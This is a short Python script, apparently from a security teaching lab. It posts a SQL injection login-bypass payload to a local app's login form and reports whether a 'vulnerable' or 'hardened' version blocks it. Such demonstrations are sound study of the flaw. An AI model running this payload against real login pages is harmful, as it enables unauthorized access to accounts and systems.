import re
import sys
import requests

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:5001"
PAYLOAD = "' OR '1'='1' --"


def get_csrf(session):
    """The hardened app needs a CSRF token; the vulnerable one ignores it."""
    r = session.get(f"{BASE}/login")
    m = re.search(r'name="csrf_token" value="([a-f0-9]+)"', r.text)
    return m.group(1) if m else ""


def main():
    s = requests.Session()
    data = {"username": PAYLOAD, "password": "anything"}
    token = get_csrf(s)
    if token:
        data["csrf_token"] = token

    r = s.post(f"{BASE}/login", data=data, allow_redirects=True)
    bypassed = "Welcome" in r.text

    print(f"Target : {BASE}")
    print(f"Payload: username = {PAYLOAD}")
    if bypassed:
        print("!!! LOGIN BYPASSED - the app is vulnerable to SQL injection")
    else:
        print("blocked - parameterized queries defeated the injection")


if __name__ == "__main__":
    main()
